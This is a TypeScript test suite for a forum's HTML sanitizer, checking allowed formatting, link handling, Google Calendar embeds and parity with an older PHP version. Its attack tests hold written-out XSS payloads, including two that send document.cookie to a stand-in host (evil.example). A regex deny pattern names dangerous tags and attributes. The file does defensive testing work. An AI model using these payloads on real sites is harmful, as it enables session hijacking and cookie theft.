// The HTML cleaner (src/html/safeHtml.ts): every case of bin/test_safe_html.php,
// with the same expected results, plus the cases where this port has to copy PHP.
import { describe, expect, it } from 'vitest';
import { isCalendarSrc, isSafeUrl, safeHtml } from '../../src/html/safeHtml.ts';

/** Nothing in the result may run script or load something it shouldn't. */
function expectHarmless(input: string, tags: readonly string[] = []): void {
  const got = safeHtml(input, tags);
  expect(got).not.toMatch(/<\s*(script|style|svg|math|object|embed|param|applet|base|link|meta|form|input|textarea)\b|\son[a-z]+\s*=|javascript:|vbscript:|data:|srcdoc|style\s*=/i);
  if (!tags.includes('iframe')) expect(got).not.toMatch(/<\s*iframe/i);
}

const AUTOMOD = ['lynch', 'night', 'tiebreaker'];
const PROFILE = ['img', 'object', 'param', 'embed', 'a'];

describe('ordinary text and formatting (unchanged)', () => {
  it.each([
    ['plain text', 'Vote: Bob', 'Vote: Bob'],
    ['ampersand without tags', 'Cops & Robbers', 'Cops & Robbers'],
    ['empty gives a space, as before', '', ' '],
    ['bold', '<b>Vote: Bob</b>', '<b>Vote: Bob</b>'],
    ['italic and underline', 'a <i>b</i> <u>c</u>', 'a <i>b</i> <u>c</u>'],
    ['line break', 'one<br>two', 'one<br>two'],
    ['strike', '<strike>no</strike>', '<strike>no</strike>'],
    ['list', '<ul><li>a</li><li>b</li></ul>', '<ul><li>a</li><li>b</li></ul>'],
    ['font colour', '<font color="red">hi</font>', '<font color="red">hi</font>'],
    ['font hex colour and size', '<font color="#ff0000" size="+1">hi</font>', '<font color="#ff0000" size="+1">hi</font>'],
    ['hover text on any allowed tag', '<font color="blue" title="+1 food">Farm</font>', '<font color="blue" title="+1 food">Farm</font>'],
  ])('%s', (_label, input, want) => {
    expect(safeHtml(input)).toBe(want);
  });

  it.each([
    ['link (when allowed)', '<a href="https://boardgamegeek.com/thread/1">t</a>', '<a href="https://boardgamegeek.com/thread/1">t</a>'],
    ['relative link', '<a href="/game/123">g</a>', '<a href="/game/123">g</a>'],
    ['new-tab link gets rel', '<a href="https://x.com/" target="_blank">x</a>', '<a href="https://x.com/" target="_blank" rel="noopener noreferrer">x</a>'],
    ['target _new link gets rel', '<a href="https://x.com/" target="_new">x</a>', '<a href="https://x.com/" target="_new" rel="noopener noreferrer">x</a>'],
    ['a typed rel is replaced', '<a href="/x" rel="opener" target="_blank">x</a>', '<a href="/x" target="_blank" rel="noopener noreferrer">x</a>'],
  ])('%s', (_label, input, want) => {
    expect(safeHtml(input, ['a'])).toBe(want);
  });

  it('custom automod tags', () => {
    expect(safeHtml('<lynch>Day</lynch> <night>N</night>', AUTOMOD)).toBe('<lynch>Day</lynch> <night>N</night>');
  });

  it('allowed tags may be given in any case', () => {
    expect(safeHtml('<A HREF="/x">x</A>', ['A'])).toBe('<a href="/x">x</a>');
  });
});

describe("tags that aren't allowed (removed, text kept)", () => {
  it.each([
    ['div', '<div>hello</div>', 'hello'],
    ['link where not allowed', '<a href="https://x.com/">x</a>', 'x'],
    ['comment', 'a<!-- hidden -->b', 'ab'],
    ['heart is text', 'I <3 you', 'I &lt;3 you'],
    ['nested tags that are not allowed', '<div><span><b>x</b></span>y</div>', '<b>x</b>y'],
    ['only removed tags gives a space', '<script>x</script>', ' '],
  ])('%s', (_label, input, want) => {
    expect(safeHtml(input)).toBe(want);
  });
});

describe('attacks', () => {
  it.each([
    ['script removed with its code', 'hi<script>alert(1)</script>!', 'hi!', []],
    ['event attribute on an allowed tag', '<b onmouseover="alert(1)">x</b>', '<b>x</b>', []],
    ['style attribute', '<b style="position:fixed">x</b>', '<b>x</b>', []],
    ['javascript link', '<a href="javascript:alert(1)">x</a>', '<a>x</a>', ['a']],
    ['img javascript src', '<img src="javascript:alert(1)">', '<img>', ['img']],
  ] as const)('%s', (_label, input, want, tags) => {
    expect(safeHtml(input, tags)).toBe(want);
  });

  it.each([
    ['javascript link, mixed case and spaces', '<a href=" JaVa\tScript:alert(1)">x</a>', ['a']],
    ['javascript link, entity-encoded', '<a href="jav&#x61;script&colon;alert(1)">x</a>', ['a']],
    ['data: link', '<a href="data:text/html,<script>alert(1)</script>">x</a>', ['a']],
    ['svg onload', '<svg onload="alert(1)"><circle/></svg>', []],
    ['img onerror (img allowed)', '<img src="x" onerror="alert(1)">', ['img']],
    ['object/embed never allowed', '<object data="x.swf"><param name="a" value="b"><embed src="x.swf"></object>', PROFILE],
    ['iframe not allowed', '<iframe src="https://evil.example/"></iframe>', []],
    ['iframe to another site', '<iframe src="https://evil.example/"></iframe>', ['iframe']],
    ['iframe srcdoc', '<iframe src="https://calendar.google.com/calendar/embed" srcdoc="<script>alert(1)</script>"></iframe>', ['iframe']],
    ['quote tricks', '<b title=">" onmouseover=alert(1)>x</b>', []],
    ['unclosed tag', '<b onmouseover=alert(1) x', []],
    ['nested script in allowed tag', '<b><i><script>alert(1)</script></i></b>', []],
    ['style tag', '<style>body{display:none}</style>x', []],
    ['textarea breakout', '<textarea><script>alert(1)</script></textarea>', []],
    ['noscript trick', '<noscript><p title="</noscript><img src=x onerror=alert(1)>">', ['img']],
    ['form and input', '<form action="https://evil.example/"><input name="password"></form>', []],
    ['meta refresh', '<meta http-equiv="refresh" content="0;url=https://evil.example/">', []],
    ['your old attack', "<script>new Image().src='https://evil.example/x.gif?p='+document.cookie</script>", []],
    ['cookie theft via img', '<img src="https://evil.example/x.gif" onload="this.src+=document.cookie">', ['img']],
    ['math with a link inside', '<math><mtext><a href="javascript:alert(1)">x</a></mtext></math>', ['a']],
    ['template content', '<template><img src=x onerror=alert(1)></template>', ['img']],
  ] as const)('%s', (_label, input, tags) => {
    expectHarmless(input, tags);
  });

  it('a javascript link with a tab in the scheme loses its address', () => {
    expect(safeHtml('<a href=" JaVa\tScript:alert(1)">x</a>', ['a'])).toBe('<a>x</a>');
  });

  it('escapes < and > inside attribute values (the one difference from PHP)', () => {
    expect(safeHtml('<b title="a<b>c&d">x</b>')).toBe('<b title="a&lt;b&gt;c&amp;d">x</b>');
  });
});

describe('Google Calendar embed (calendar guide)', () => {
  it('keeps a calendar iframe and its sizes, drops its style', () => {
    expect(safeHtml('<iframe src="https://calendar.google.com/calendar/embed?src=a%40group.calendar.google.com" width="640" height="400" frameborder="0" scrolling="no" style="border:0"></iframe>', ['iframe']))
      .toBe('<iframe src="https://calendar.google.com/calendar/embed?src=a%40group.calendar.google.com" width="640" height="400" frameborder="0" scrolling="no"></iframe>');
  });
  it('keeps the old calendar address', () => {
    expect(safeHtml('<iframe src="http://www.google.com/calendar/embed?src=a"></iframe>', ['iframe']))
      .toBe('<iframe src="http://www.google.com/calendar/embed?src=a"></iframe>');
  });
  it('keeps a calendar address starting with //', () => {
    expect(safeHtml('<iframe src="//www.google.com/calendar/embed?src=a"></iframe>', ['iframe']))
      .toBe('<iframe src="//www.google.com/calendar/embed?src=a"></iframe>');
  });
});

describe('copied from PHP', () => {
  it('reads <noscript> with scripting off, as PHP does (dropped either way)', () => {
    expect(safeHtml('a<noscript><b>x</b></noscript>b')).toBe('ab');
  });
  it("lets $ match before a final newline in attribute checks, as PHP's patterns do", () => {
    expect(safeHtml('<font color="red\n" size="+1\n">x</font>')).toBe('<font color="red\n" size="+1\n">x</font>');
    expect(safeHtml('<font color="red\nx">x</font>')).toBe('<font>x</font>');
  });
  it('keeps a no-break space escaped, as PHP does', () => {
    expect(safeHtml('a\u00a0b<br>')).toBe('a&nbsp;b<br>');
  });
  it('parses in a <body>, so an open paragraph closes', () => {
    expect(safeHtml('<p>x<p>y', ['p'])).toBe('<p>x</p><p>y</p>');
  });
});

describe('isSafeUrl and isCalendarSrc', () => {
  it.each([
    ['https://x.com', true],
    ['/relative', true],
    ['mailto:a@b.c', true],
    ['MAILTO:a@b.c', true],
    ['javascript:x', false],
    ['\u0001java script:x', false],
    ['data:x', false],
  ])('isSafeUrl(%j)', (url, want) => {
    expect(isSafeUrl(url, ['http', 'https', 'mailto'])).toBe(want);
  });

  it('trims as PHP does: ASCII spaces only', () => {
    expect(isCalendarSrc('  https://calendar.google.com/calendar/x\n')).toBe(true);
    expect(isCalendarSrc('\u00a0https://calendar.google.com/calendar/x')).toBe(false);
    expect(isCalendarSrc('https://calendar.google.com.evil.example/calendar/')).toBe(false);
  });
});
